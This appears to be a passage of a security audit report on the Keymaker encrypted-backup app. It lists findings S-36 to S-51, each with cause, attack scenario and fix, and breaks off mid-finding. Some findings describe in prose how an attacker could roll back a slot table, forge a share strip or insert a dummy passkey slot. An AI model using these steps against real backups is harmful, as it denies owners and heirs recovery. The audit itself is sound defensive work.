Decide in docs/FORMAT-V2-DESIGN.md §4.1.1 first (design -> Python -> TypeScript order). Options: (a) pin the normalisation to a named Unicode version and have writers refuse or warn on passwords containing code points unassigned in that version; or (b) keep runtime NFC on write but, on an authentication failure, have readers retry the slot with the alternative encodings (raw input, NFD-then-encode) before reporting failure, documenting the cost of the extra KDF runs. Either way add a note to docs/RECOVERY.md and add at least one post-pinned-version composing sequence to the conformance vectors so the parity gate compares the emitted KDF-input bytes.

**Prior record**

Not recorded. docs/ROADMAP.md B5 (line 46) covers a different NFC issue (the legacy IBTZ path skipping normalisation); nothing in the roadmap or FORMAT-V2-DESIGN.md mentions Unicode-version dependence.

### S-36

**v3/v4 slot_table_mac has no freshness, so an earlier authentic slot table can be restored and a later-enrolled slot stripped**

- Kind. vulnerability
- Severity. low
- Status. Partly recorded
- Location. `src/lib/keym-v2.ts:732`
- Demonstrated by running code. yes
- Reported by 3 finder(s), checked by 5 verifier(s). All verdicts were "confirmed".

**What is wrong**

The MAC message is only `core_header ‖ slot_count ‖ records` under a key derived from the master key (keym-v2.ts:718-737, verified at 747-759; reference/keym2.py:1271-1309). Enrolment and revocation deliberately keep the master key, the container_id and the payload unchanged (v3 §5.3 step 5). So every earlier state of the same container's head is still a validly MACed head for the current payload.

An attacker with no secret, who holds an earlier copy of the file and can write the current one, can put the old head back (or simply the old file, since the payload is byte-identical). verifySlotTable / verify_slot_table then return true. If a share set or passkey was enrolled after creation, that slot is gone and the owner is told nothing. This is the §1.1 strip attack v3 exists to make detectable.

requireAuthenticSlotTable also passes, so later enrolments build on the rolled-back table.

The design text and UI claim otherwise:
- FORMAT-V3-DESIGN.md:215-217: "authorised revocation and unauthorised stripping produce different files: the first carries a valid MAC, the second does not".
- container-inspector.tsx:611: "a change made without a key is reported".
- README.md:466 makes the same claim.

v3 §7 lists only the opposite direction ("Revocation against an older copy"); this limitation is not recorded.

Reach: the web app writes all slots in one write at creation (crypto-worker.ts:785-796), so its default flow never produces an earlier valid head. The exposure is containers edited after creation with `keym2.py add-shares` / `add-passkey` or the exported addShamirSlotKeym2 / addPasskeySlotKeym2.

**How it plays out**

1. The owner creates a v3 or v4 backup with a password and syncs it to cloud storage.
2. Later the owner runs `keym2.py add-shares` to enrol a 2-of-3 share set for heirs and replaces the file.
3. Anyone who kept the day-1 file and can write the current one (cloud version history, a sync provider, someone who copied the USB stick earlier) restores the day-1 bytes.
4. The owner's password opens it with slot_table_authentic = True and no warning in the app, the page or the CLI.
5. The heirs' strips now fail with the generic "decryption failed", which is found only at inheritance time.

The same rollback silently undoes a remove_slot.

**Suggested fix**

A self-contained file cannot detect replacement by an older genuine version of itself, so this is mainly an honesty and procedure fix:
1. Add the limitation to FORMAT-V3-DESIGN §7 and correct §5.3's "different files" sentence, the README row and the inspector line: the MAC detects edits by someone without the master key that do not reproduce a previously sealed table.
2. Have `keym2.py add-shares` / `add-passkey` (and any future UI enrolment) say that every earlier copy must be replaced or destroyed, and that an earlier copy substituted for this one verifies as authentic.
3. Optionally offer enrolment as a fresh container (new master key and container_id) when the payload is small, so an old head cannot be grafted onto the new payload. Whole-file replacement by the older backup remains possible.
4. Recommend an heir-path rehearsal after any enrolment, and again periodically.

**Prior record**

Partly recorded. docs/FORMAT-V3-DESIGN.md §5.3 "What revocation does not do" and §7 "Revocation against an older copy", README.md:506, SECURITY.md:74 and docs/AUDIT-BRIEF.md:81 cover an older copy still opening with a removed secret. None records that restoring an older table passes slot_table_mac and defeats strip detection; a grep for rollback/replay/freshness across README.md, SECURITY.md and docs/*.md found nothing on this.

### S-37

**One-time recovery shares can be shown for a backup that is then discarded when Stop or a pill click lands in the await after share issuance**

- Kind. bug
- Severity. low
- Status. Partly recorded
- Location. `src/components/encryptor/use-encryptor-state.ts:2760`
- Demonstrated by running code. no, code reading only
- Reported by 4 finder(s), checked by 4 verifier(s). All verdicts were "confirmed".

**What is wrong**

After encryptViaWorker resolves, the hook calls setIssuedShares(...) at lines 2731-2739 and only afterwards delivers the container. The comment at 2740-2756 states the invariant: "Do not put an `await` between here and the delivery below", because otherwise shares can be displayed and the container silently not delivered. Line 2760 now breaks that invariant: `const digest = await sha256Hex(new Uint8Array(resultBuffer));` followed by `if (isStale()) return;` at 2761. sha256Hex awaits crypto.subtle.digest, which is a real task boundary (longer for a container near the 100 MB cap).

The auto-lock cannot land there (it is gated on isLoadingRef, lines 1629/1653/1657), and a mode change or Wipe goes through clearSensitiveState, which clears issuedShares (line 1464). Two paths bump opSeqRef without clearing issuedShares: cancelOperation (Stop, line 1289) and handleInputTypeChange (line 1726). If either runs during the digest await, the operation returns at 2761: no download is triggered and no output text is set, the worker's container is dropped, but the shares dialog (open when issuedShares !== null, shares-dialog.tsx:50) is on screen with strips the worker generated exactly once. Text mode has a second such gap at 2778-2782 (await loadKeym2()), which the code acknowledges as usually a microtask.

The window is narrow: once the modal dialog paints it covers the Stop button, so the click has to be already queued when the worker's answer arrives, i.e. roughly one frame.

**How it plays out**

A user seals a file with a share set (k-of-n, or §4.8 password-and-shares), loses patience and clicks Stop at the instant the worker's answer arrives. The click is processed during the sha256 await. The toast says "The encryption was cancelled", no file is downloaded, and the shares dialog opens with "Save these N shares now". If the user prints or writes those strips down and later re-runs the encrypt, they can end up holding (or distributing to heirs) a strip set that opens nothing, alongside or instead of the real one. That is a silent recovery failure found only when the strips are needed.

**Suggested fix**

Compute the digest before issuing the shares (move the sha256Hex await above line 2731 and re-check isStale() after it), so that setIssuedShares and the delivery are again in one synchronous run. Alternatively clear issuedShares on the stale return at 2761/2765/2772/2782. Add a browser test that goes stale during the digest and asserts the shares dialog is not shown without a delivered container.

**Prior record**

The invariant is documented in the code comment at use-encryptor-state.ts:2740-2756, and docs/ROADMAP.md:1627 mentions an earlier "shares shown before the commit" defect in the streamed path. This specific gap (the digest await added for Section 06e) is not recorded in SECURITY-AUDIT.md, docs/reports/ or the roadmap as far as I could find.

### S-38

**Opening with a passkey tries only the first passkey slot, so a prepended dummy slot disables the passkey path**

- Kind. vulnerability
- Severity. low / info
- Status. Partly recorded
- Location. `src/components/encryptor/use-encryptor-state.ts:2944`
- Demonstrated by running code. no, code reading only
- Reported by 2 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

The decrypt flow calls passkeySlotSaltsKeym2 (keym-v2.ts:2603), which returns one salt per parseable type-0x01 slot in table order, and then asks the authenticator for `derivePrfSalt(salts[0])` only. Slot records are not authenticated before a slot opens, and a type-0x01/HKDF record with a random salt and random wrapped key passes parseKeym2Slot. Anyone who can write the file can insert such a record ahead of the real passkey slot and bump slot_count. The PRF output is then for the wrong salt, no slot unwraps, and the result is the generic "Decryption failed.". Because the v3 slot-table verdict is only computed after a slot opens, the "unlock methods have changed" warning is never reached on this path. The same defect applies with no attacker to any container carrying two passkey slots: the second key can never open it in the app.

**How it plays out**

Attacker with write access to a v3 backup inserts 96 random-looking bytes as slot 1 and sets slot_count to 3. The owner taps their passkey, is told decryption failed, and sees no tamper warning; it reads as a broken or wrong passkey. The password slot still works (and, if used, does raise the slot-table warning), so impact is limited to the passkey path and to misleading the user about why it failed.

**Suggested fix**

Request PRF outputs for every passkey slot salt in one assertion where the authenticator allows it (PRF evalByCredential or a second eval input), or retry the next salt on failure with a stated reason. Failing that, when a passkey attempt fails and the table holds more than one passkey slot, say so instead of the generic failure.

**Prior record**

docs/ROADMAP.md:878-880 (§4.4 "Known limitation, recorded rather than hidden: the first passkey slot is the one used") and the code comment at src/components/encryptor/use-encryptor-state.ts:2922-2929. The slot-reorder/prepend consequence and the stale doc comment at src/lib/keym-v2.ts:2594-2597 are not recorded.

### S-39

**One forged low-index strip built from public data makes a set holding enough genuine strips fail with a generic error**

- Kind. vulnerability
- Severity. low
- Status. Partly recorded
- Location. `src/lib/keym-v2-shamir.ts:511`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

combineShares() (and combine_shares in reference/keym2.py:1640) reconstructs from exactly the k lowest-indexed distinct shares, as §4.6/§6 require. The share checksum is an unkeyed truncated SHA-256 and the set id is derived from the slot salt, which is in the clear in the container, so anyone who has seen the container or one strip can mint a well-formed strip with index 1 and an arbitrary value. If that strip is among those supplied, it is always selected, the reconstructed secret is wrong, the slot does not unwrap, and slotSecretFor/unwrapCandidates report the same generic failure as a wrong password. No other k-subset is tried and nothing identifies which strip is bad, even though k genuine strips are present. Two strips with the same index and different values reject the whole set the same way. This cannot cause a wrong secret to be accepted (the slot AEAD stops that); the impact is denial of recovery to heirs who do not think to drop strips one at a time.

**How it plays out**

A 2-of-3 set: heirs hold genuine strips 2 and 3. A dishonest holder of strip 1 (or anyone with the container file) hands over a forged KMSHARE2 strip with index 1. The heirs paste all three, as the UI encourages ("at least the number of shares"); the tool says the strips did not open the backup and to check each one for typos. All three pass their checksum, so there is nothing for them to find.

**Suggested fix**

Keep the deterministic k-lowest rule for the primitive, but at the unlock layer, when more than k strips are supplied and the first selection fails to unwrap the slot, try the other k-subsets (at most C(16,k), each an HKDF plus one AEAD for 0x02) and report which strip was excluded. At minimum, change the failure text for the >k case to tell the user to retry with exactly k strips, leaving one out at a time. Record the forged-strip denial in the threat model as an accepted risk rather than an open question.

**Prior record**

Partly known. docs/AUDIT-BRIEF.md:80 lists a dishonest share holder supplying a wrong share as an open Question. scripts/shamir-adversarial.mts:30-37 documents that shares are unauthenticated by design and that the slot AEAD is what stops a forged share. docs/reports/REVIEW-2026-10-22.md:176 (item 6) notes the brief was not updated. docs/FORMAT-V2-DESIGN.md:760-767 and 2209-2213 specify the lowest-k rule and note "both fail either way". None of these records the availability consequence (k genuine strips present, recovery still fails, no subset retry, no identification of the bad strip).

### S-40

**Out-of-memory while opening a payload is reported as a possibly wrong password and the opened stream is not discarded**

- Kind. bug
- Severity. low
- Status. Partly recorded
- Location. `src/lib/keym-v2.ts:2790`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

`decryptKeym2` calls `openKeym2Stream`, which returns holding the payload keys and chunk 0's plaintext, and then allocates the whole output with `new Uint8Array(opened.plaintextLength)` at line 2790. That allocation sits before the `try` whose `finally` calls `opened.discard()`.

If the allocation throws a RangeError:
1. `discard()` never runs, so chunk 0's plaintext (up to 1 MiB) and the ChaCha payload key (for ChaCha and chained containers) stay un-erased in the heap.
2. The RangeError is not a KeymakerError, so `decryptData` (src/lib/keymaker-crypto.ts, catch near line 1689) collapses it to "Decryption failed. The password or key file may be incorrect, or the data may be corrupted."

The same mislabel can come from `open()` (lines 1248-1270). Its blanket `catch { return null; }` turns any exception from `crypto.subtle.decrypt` or noble, including an allocation failure for a 1 MiB chunk, into a failed-authentication result. `drain` then rejects with the generic error, and for chunk 0 the slot walk treats the correct key as a wrong candidate.

This is the same class as the Argon2id allocation issue fixed in October (item 2.4), but on the payload buffers, which that fix did not touch.

**How it plays out**

A user opens a legitimate backup near the 100 MB in-memory cap on a memory-constrained device such as a phone. The page already holds the container (about 100 MB) and now needs another 100 MB for the plaintext. The allocation fails after the slot has already unwrapped and chunk 0 has verified.

The user, whose password is correct, is told it may be incorrect or the data corrupted. They may conclude the backup is lost or start trying other passwords, when the real remedy is a device with more memory or the Python tool. No attacker is involved and no data is lost.

Secondary effect: chunk 0's plaintext and the ChaCha key are left unzeroed until garbage collection.

**Suggested fix**

Move the output allocation inside the try (or wrap it) so `opened.discard()` always runs. Convert a RangeError there into a typed KeymakerError, for example a memory-unavailable code like the one added for Argon2id, so it passes `isUserFacingError`.

In `open()`, let RangeError / out-of-memory exceptions propagate as that typed error instead of returning null; keep null only for authentication failures (OperationError from WebCrypto, noble's invalid-tag error).

**Prior record**

Payload-buffer path not recorded. Sibling of docs/reports/REVIEW-2026-10-22.md item 2.4 (line 65, Argon2id allocation failure reported as wrong password), which docs/reports/REVIEW-2026-11-10.md:63 still lists as open, not fixed.

### S-41

**Legacy IttyBitz structural failures are untyped and reported as a possible wrong password**

- Kind. bug
- Severity. low
- Status. Partly recorded
- Location. `src/lib/keymaker-crypto.ts:1499`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

The frozen legacy core (src/lib/crypto.ts) signals structural problems with plain Errors: 'This file was encrypted with a newer version of IttyBitz. Please update the app.' (line 225) and 'Invalid encrypted data format.' (line 230, any IBTZ v1 file of 33 bytes or fewer, or any unrecognised blob of 28 bytes or fewer that falls through to v0). decryptData's legacy branch (keymaker-crypto.ts:1621-1635) has no error mapping of its own, so these leave as plain Errors; the worker replaces the text with 'Decryption failed.' (crypto-worker.ts:860-864) and the UI shows 'The password or key file may be incorrect, or the data may be corrupted.' The v1 KEYM path reports the equivalent conditions as typed 'too short' / 'newer KEYM version' errors. Inside legacyDecryptWithNormalizationFallback, line 1499 ('if (isUserFacingError(error)) throw error;', commented 'A structural complaint means the file is wrong ... Fail immediately') can never be true because crypto.ts throws no KeymakerError, so the intended distinction does not exist on this path. No extra KDF work results, since both structural throws happen before derivation.

**How it plays out**

A legacy .ibtz backup truncated by a failed copy to under 34 bytes, or one written by a later upstream IttyBitz with a higher version byte, is chosen with the correct password. The app says the password may be incorrect; the specific and accurate message the legacy core produced is discarded. Impact is misdiagnosis only, softened by the generic message also mentioning corruption.

**Suggested fix**

Without touching the frozen core, pre-check in decryptData's legacy branch: for 'ibtz-v1' throw KeymakerError('unsupported-version') when byte 4 > 1 and KeymakerError('malformed-container') when the length is <= 33; for 'ibtz-v0' throw malformed-container when the length is <= 28. That also makes line 1499 meaningful.

**Prior record**

Partially: docs/reports/UAT-2026-08-14.md:42 (U12 / audit B4, "Malformed-input error whitelist is arbitrary ... other malformed shapes get the wrong-password message") describes this class; docs/ROADMAP.md:465 marks U12/B4 as "Shipped in Phase 1 as typed error codes". The legacy IBTZ path is a residual that fix did not cover; it is not separately recorded.

### S-42

**Self-extracting page keeps recovered plaintext and key material with none of the app's post-decrypt protections**

- Kind. vulnerability
- Severity. low
- Status. Partly recorded
- Location. `src/lib/keym-v2-selfextract.ts:555`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

On success the page writes the recovered text straight into a visible readonly textarea (`outEl.value = text`), creates a blob: URL over the plaintext bytes, and returns. Nothing is masked, nothing times out, and nothing is wiped: `plain`, `masterKey`, the PBKDF2 output `sk`, the KDF input (which contains the password bytes) and every chunk in `parts` are left to the garbage collector, and the textarea plus blob URL hold the secret until the next attempt (`forget()`) or the tab is closed. The app, by contrast, blurs decrypted text until the user reveals it (secret-form.tsx:1678 `!showDecryptedText && "blur-xs"`), wipes output on auto-lock/pagehide (use-encryptor-state.ts ~1399, ~1646) and secureErase()s intermediate keys. The page is, by its own documentation, the artefact opened 'on a machine nobody vetted'.

**How it plays out**

An heir opens the page on a shared or borrowed computer, decrypts, copies the seed phrase and walks away without closing the tab: the seed remains on screen in clear text indefinitely, and the 'Save the recovered file' link keeps serving it. Anyone who later reaches the machine, or anyone able to see the screen at the moment of decrypt, reads the secret. No remote attacker is involved; this is exposure at rest in an open tab and shoulder-surfing.

**Suggested fix**

Zero masterKey, sk, kdfInput and the per-chunk buffers after use; show the text behind an explicit 'Show' control (or at least a 'Hide and clear' button that calls forget()); call forget() on pagehide and after an idle timeout. Update the pinned script hash.

**Prior record**

Partly known: docs/reports/REVIEW-2026-11-10.md:87 (section 4, P3, open) "The self-extracting page erases no key material. Success sets an empty status (October 2.10)". REVIEW-2026-10-22.md:518 covers only the silent-success half of 2.10. The unmasked output and the lack of a timeout/clear control are not recorded.

### S-43

**Audio decoded-sample cap applies only after decodeAudioData has allocated the full buffer**

- Kind. bug
- Severity. low
- Status. Partly recorded
- Location. `src/lib/audio-stego.ts:310`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

decodeToPcm16 awaits `ctx.decodeAudioData(file.slice(0))` at line 310 and only then compares `frames * channels` with MAX_DECODED_SAMPLES (line 324). The comment at 319-323 says the bound is applied "before the allocation", but that is only true of the Int16Array on line 329. The browser has by then decoded the entire file into Float32 channel data (4 bytes per sample, plus resampling to the device rate). The only pre-decode limit is the 100 MB file-size cap in onCarrierChange (audio-stego-tool.tsx:239).

**How it plays out**

A carrier of up to 100 MB of low-bitrate Opus/Vorbis/MP3 (many hours of audio, crafted or simply a long recording) is picked. decodeAudioData allocates several gigabytes of float PCM before the refusal message can be shown, so the tab is OOM-killed or the device stalls. Any password or secret text already typed into the tab is lost. This is denial of service only; nothing is disclosed.

**Suggested fix**

Lower the file-size cap for non-WAV carriers to a size whose worst-case decode is acceptable, or estimate duration from container headers before decoding. Correct the comment so the stated bound matches what is bounded.

**Prior record**

docs/reports/REVIEW-2026-10-22.md:114 lists PR #267 "audio decode bound" as landed. That bound is the post-decode Int16Array check at audio-stego.ts:324; I found no record of the decoder's own pre-bound allocation as a residual (searched docs/ only).

### S-44

**"Check now" verifies the service-worker cache, not the document the tab is running**

- Kind. bug
- Severity. low
- Status. Partly recorded
- Location. `src/components/sealed-status.tsx:110`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

verifyCachedBuild() asks the controlling worker for its cache name (line 120), reads SHA256SUMS from that cache (137) and hashes the cached copies of the listed files (160-169). But public/sw.js serves navigations network-first and deliberately does not write the response back to the cache (sw.js:249-268), so when online the HTML actually executing in the tab is whatever the network returned, never the cached '/' that the check hashes. After a deploy the new worker installs and waits (no skipWaiting), the old worker keeps control, and a navigation fetches the NEW build's HTML (sw.js comment at 257-259 says exactly this). That HTML requests new content-hashed chunks; ownMatch misses, they are fetched from the network and put into the OLD cache by cacheResponse (sw.js:282-289). Those entries are not in the old manifest, and the loop at 160-169 only iterates manifest entries, so unlisted cache entries are never examined. Result: the tab runs build B, while the panel says 'N of N cached files match the manifest this build shipped' and prints build A's manifest sha256 as 'the digest Verify this build should agree with'. The panel text 'Check the files this page is running' and the header comment ('the set of files this page runs is the set its manifest names') are not what the code establishes.

**How it plays out**

Routine release: user has build A cached, the site deploys build B, user opens the app online before accepting the update prompt. The page is B's HTML and B's chunks. They press Check now: green OK, digest of A's SHA256SUMS. Comparing with sha256sum SHA256SUMS on a fresh mirror (B) gives a mismatch that looks like tampering; comparing with a saved digest of A gives a match for code that is not running. The same gap means any response a server returns under /_next/static/ gets cached and served cache-first without ever being covered by the check. A fully hostile host can fake the panel anyway (documented), so the impact is a misleading consistency result, not a bypass of the external cosign procedure.

**Suggested fix**

Bind the check to the running document: have the page compare the build id baked into its own asset paths/commit with the controlling worker's CACHE_VERSION and report 'this tab is running a newer build than the cache; accept the update, then check' instead of OK when they differ. Also enumerate cache.keys() and report (or fail on) entries under the scope that the manifest does not list, and reword the row to 'the files cached for offline use'.

**Prior record**

docs/reports/PQC-AUDIT-2026-12-03.md:113 (N-9) records the sealed status only as a "same-origin consistency check, not authenticity". The pending-update wrong-build case and the unlisted-cache-entries gap are not recorded there; tests/browser/sealed-status.spec.ts:241-259 documents the deliberate choice not to alarm during a pending update, but not the consequence.

### S-45

**Two Keymaker deployments on one origin delete each other's offline cache**

- Kind. bug
- Severity. low
- Status. Partly recorded
- Location. `public/sw.js:198`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

Ownership is decided by `key.startsWith(CACHE_PREFIX) && key !== CACHE_VERSION` with `CACHE_PREFIX = 'keymaker-'` (line 18). The name carries the build id but nothing about the scope or base path. KM-R06 fixed eviction of unrelated apps, but a second copy of this same app on the same origin (a release-pinned copy next to the rolling `main` build, a staging path, a renamed repo left published) uses the same prefix. Each copy's activate handler deletes the other's cache. The victim's worker stays registered and keeps answering: `ownMatch` reopens an empty cache, so offline navigations fail. It does not recover online either, because the fetch handler deliberately never writes navigation HTML back (lines 251-263) and install does not run again until that copy ships a new release.

**How it plays out**

The owner publishes a tagged-release build at /Keymaker-release/ beside /Keymaker-v2/ (REVIEW-2026-11-10 already notes the live site serves `main`, not a release). A user who relies on one copy offline visits the other once. The second copy's activation deletes the first copy's cache. Later, offline, the first copy fails to load, with no warning in between. The sealed-status check would show 'cache is not available' only if the user happened to run it.

**Suggested fix**

Put the scope in the cache name, e.g. `keymaker${BASE.replace(/\W/g,'-')}-<buildId>`, with the prefix test built from the same string. Have WHICH_CACHE and sealed-status accept the new shape, and add a seed in the isolation spec for a `keymaker-` cache belonging to a different base path.

**Prior record**

Related to KM-R06 (neighbouring-app eviction, fixed; referenced at public/sw.js:175 and tests/browser/sw-cache-isolation.spec.ts:6). A grep of the repo for the same-app, different-path case found no record of it.

### S-46

**A tab holding unsaved work after another tab accepts an update loses chunks it has not loaded and can run a mixed build**

- Kind. bug
- Severity. low
- Status. Partly recorded
- Location. `public/sw.js:204`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

When one tab accepts the update, the new worker activates, deletes the old `keymaker-*` cache (line 204) and claims all clients. A tab marked `data-keymaker-holding` is deliberately not reloaded (layout.tsx:213-224) and keeps running old page code. The comment there says the only cost is 'fetching a part it has not loaded yet while offline'. It is wider than that. The old content-hashed chunk URLs are gone from the new cache, and also from the server, because the deploy replaced them. So a lazy import in the held tab fails online too (a 404, which `cacheResponse` will not store). Separately, `${BASE}/crypto-worker.js` is not content-hashed and is served cache-first from the new cache, so if the held tab has not spawned its worker yet (crypto-client.ts:164), it gets the new build's worker against the old page's message protocol. That is the reverse of the mixed build already recorded for the waiting phase.

**How it plays out**

Tab A shows one-time recovery shares or an unsaved backup. The user accepts the update banner in tab B. Tab A now says 'Keymaker was updated in another tab. Save your work, then tap to reload'. If saving needs a part of the app tab A has not loaded yet (a lazily imported view, the in-thread crypto fallback, a first use of the worker), that step fails or runs old page code against a new worker, at the moment the user is told to save.

**Suggested fix**

Do not evict the previous cache while any client still runs it: on activate, keep the old cache if `clients.matchAll()` shows other windows and delete it on a later activation or on a message from the held tab once it reloads; have the fetch handler fall back to the previous `keymaker-*` cache for `_next/static/` misses. Content-hash or version-stamp crypto-worker.js so page and worker cannot mix (also closes REVIEW-2026-10-22 item 26).

**Prior record**

Partly recorded. docs/reports/REVIEW-2026-11-10.md line 54 records the opposite mix during the waiting phase ("A waiting update runs a mixed build": new page, old crypto-worker.js). The held-tab behaviour is the fix for that review's item 2.2, cited at src/components/encryptor/use-encryptor-state.ts:3748. I did not open the review's item 2.2 text itself. I did not find the online chunk 404 or the new-worker-under-old-page case for a held tab recorded.

### S-47

**keym2.py command-line secret warnings are wrong in both directions**

- Kind. bug
- Severity. low
- Status. Partly recorded
- Location. `reference/keym2.py:6633`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

warn_argv_secrets tests `getattr(args, "shares", None)`. For `add-shares`, `shares` is the integer N from `--shares N`, so every enrolment prints the "--share was read from the command line ... key material" warning although no share was on the command line. In the other direction, line 7266 takes `args.password` directly whenever shares or a PRF output are present and skips resolve_password, which is the only place the --password warning is printed. `decrypt --password P --shares-from file` therefore exposes the password in argv and shell history with no warning.

**How it plays out**

The warning meant to alarm is printed on every `add-shares` run and becomes noise the owner learns to ignore. An heir who supplies both a password and shares on the command line is never told the password is now in shell history and visible in the process list.

**Suggested fix**

Give decrypt's `--share` its own dest (e.g. share_texts) or gate that warning on `args.cmd == "decrypt"`. Move the --password warning into warn_argv_secrets so it fires whenever `args.password is not None`, independent of which secrets are also supplied.

**Prior record**

The false add-shares warning is already recorded in docs/reports/REVIEW-2026-10-22.md section 2 item 24 (line 162; checklist line 240, still unchecked) and docs/reports/REVIEW-2026-11-10.md line 90. The missing --password warning when shares or a PRF output are supplied was not found in docs/ (grep for warn_argv and the warning text returned only the item-24 entries).

### S-48

**Signed manifests carry no version or freshness, so any older signed deployment verifies forever**

- Kind. vulnerability
- Severity. low
- Status. Recorded before, still open
- Location. `scripts/verify-manifest.mjs:123`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 2 verifier(s). All verdicts were "confirmed".

**What is wrong**

scripts/sign-manifest.mjs signs only the bytes of out/SHA256SUMS (line 96, `sign(payload)`), and scripts/build-manifest.mjs deliberately writes nothing but `<digest>  <path>` lines (lines 103-108: no commit, version or time). verifyManifestSignature (verify-manifest.mjs lines 123-132) checks only the bundle shape, the certificate identity and the issuer. Every deployment from main is signed under the same identity, `deploy.yml@refs/heads/main`, so the check cannot tell the current deployment from any earlier one. The cosign command in docs/VERIFYING.md (lines 72-78) has the same property. The "What this does not prove" section of VERIFYING.md (lines 330-356) does not mention it, and the comment in next.config.js lines 21-22 says "the manifest records" the commit, which it does not.

**How it plays out**

An attacker who controls what the origin serves replays a complete older deployment (files, SHA256SUMS and SHA256SUMS.sigstore) that predates a security fix. A user who follows VERIFYING.md gets `sha256sum -c` OK and a valid signature from the correct identity, and concludes the site is genuine, while running a build with a known, since-fixed defect. The only hint is the commit shown on the served verify page, which the user has no instruction to compare against main.

**Suggested fix**

Give the verifier something to compare. Options: have verify-manifest.mjs print the certificate's source commit (the Fulcio certificate already carries the workflow SHA) and signing time, and document comparing that commit with the head of main or the expected tag; or accept an expected commit argument and fail on mismatch. At minimum add rollback to the "What this does not prove" list in docs/VERIFYING.md and correct the next.config.js comment.

**Prior record**

docs/reports/REVIEW-2026-11-10.md:48 (section 3, P2, open): "Verification has no freshness check. Any past signed deployment verifies forever." No matching entry found in docs/ROADMAP.md or SECURITY-AUDIT.md.

### S-49

**No unload guard, so reload, tab close, a same-tab link or a missed file drop discards one-time shares or an unsaved backup**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `src/components/encryptor/use-encryptor-state.ts:4032`
- Demonstrated by running code. no, code reading only
- Reported by 3 finder(s), checked by 3 verifier(s). All verdicts were "confirmed".

**What is wrong**

`holdsUnsaved` (3754-3763) only sets a `data-keymaker-holding` attribute, which the service-worker update script reads. A grep of src/ and public/ finds no `beforeunload` handler.

The command-bar entry "Verify this build" does `window.location.assign(`${BASE_PATH}/verify.html`)` in the same tab (4032). The same applies to a reload, closing the tab or any other navigation: an unexported Text-mode container, whose plaintext was already cleared at seal, is lost without a prompt.

On `pagehide` the lock keeps the container in state (1606-1611), so a back-forward-cache restore may bring it back, but that is not guaranteed.

The Ctrl+K handler is blocked while shares are on screen (528), so the shares case needs a reload or tab close rather than the command.

**How it plays out**

1. Seal a note in Text mode. The container is on screen and not yet copied or downloaded.
2. Press Ctrl+K, choose "Verify this build" (or hit F5 / close the tab by mistake).
3. The page navigates with no warning. Plaintext was cleared at seal and the ciphertext is gone with the page.

**Suggested fix**

Register a `beforeunload` handler while `holdsUnsaved` is true, and open verify.html in a new tab (or confirm first) when the page holds an unsaved backup.

**Prior record**

Partly: docs/reports/REVIEW-2026-11-10.md:39 (item 2) records that the `beforeunload` prompt was not added, for the update-reload case only. The missed-drop and same-tab verify-link routes are not recorded in docs.

### S-50

**A File-mode backup exists only in one auto-triggered download with no way to download it again**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `src/components/encryptor/use-encryptor-state.ts:2766`
- Demonstrated by running code. no, code reading only
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

For files at or below the in-memory cap, processData calls triggerDownload(blob, outName) once (line 2766), stores `setCreated({ armored: "", digest, inputType: "file" })`, clears the chosen file and the password, and has already shown any one-time recovery shares (lines 2731-2739). The page cannot observe whether the browser kept the download, but the receipt states "The file was downloaded as it was sealed; nothing else of it is kept here" (secret-form.tsx:1628) and the steps say "Downloaded when it was written" (backup-workflow.ts:337). There is no "Download again".

**How it plays out**

A browser that asks before saving (Firefox "always ask", iOS Safari) or blocks the automatic download: the user cancels or misses the prompt. The page shows "Sealed." and a shares dialog whose strips open a container that never reached disk. The source file is still on disk, so nothing is lost outright, but the owner must re-pick, retype and re-derive, and may already have filed the useless strips; with "The strips need the password too" the first set is indistinguishable from a working one except by set code.

**Suggested fix**

Keep the sealed Blob until wipe, lock or the next job and offer "Download again" on the receipt and Recovery tab; say "download requested" everywhere until a verify of the saved file matches the digest.

**Prior record**

docs/reports/REVIEW-2026-10-22.md section 2 item 2 (lines 52-55; filed P1, settled P2, with the fix proposed: keep the sealed Blob in state and offer "Download again"); also line 507 and line 611 of the same report. Restated as open in docs/reports/REVIEW-2026-11-10.md line 55 and recommendation 2 (line 123).

### S-51

**A pasted KEYM1 or legacy blob that fails to base64-decode is reported as a wrong password**

- Kind. bug
- Severity. low
- Status. Recorded before, still open
- Location. `src/components/encryptor/use-encryptor-state.ts:2851`
- Demonstrated by running code. yes
- Reported by 1 finder(s), checked by 1 verifier(s). All verdicts were "confirmed".

**What is wrong**

In the text decrypt path, base64ToUint8Array(blobText) (shared.ts:72-79) calls atob with no guard. atob throws a DOMException InvalidCharacterError on any character outside the base64 alphabet and ASCII whitespace: a non-breaking space or zero-width character introduced by an email or chat client, a typo, an uppercase 'KEYM2:' prefix (the ':' is invalid), or a length that is 1 mod 4 after truncation. The exception is not a KeymakerError, so the catch at use-encryptor-state.ts:3309-3313 replaces it with 'Decryption failed. The password or key file may be incorrect, or the data may be corrupted.' The same file's file-mode path wraps the identical decode and throws a typed 'That file holds KEYM1: text, but it is not intact ... Nothing was tried against your password' (shared.ts:687-691), so the two inputs give opposite diagnoses for the same damaged text. KeymakerError's own doc comment (keymaker-crypto.ts:395-400) calls this the worst wrong answer for a backup tool.

**How it plays out**

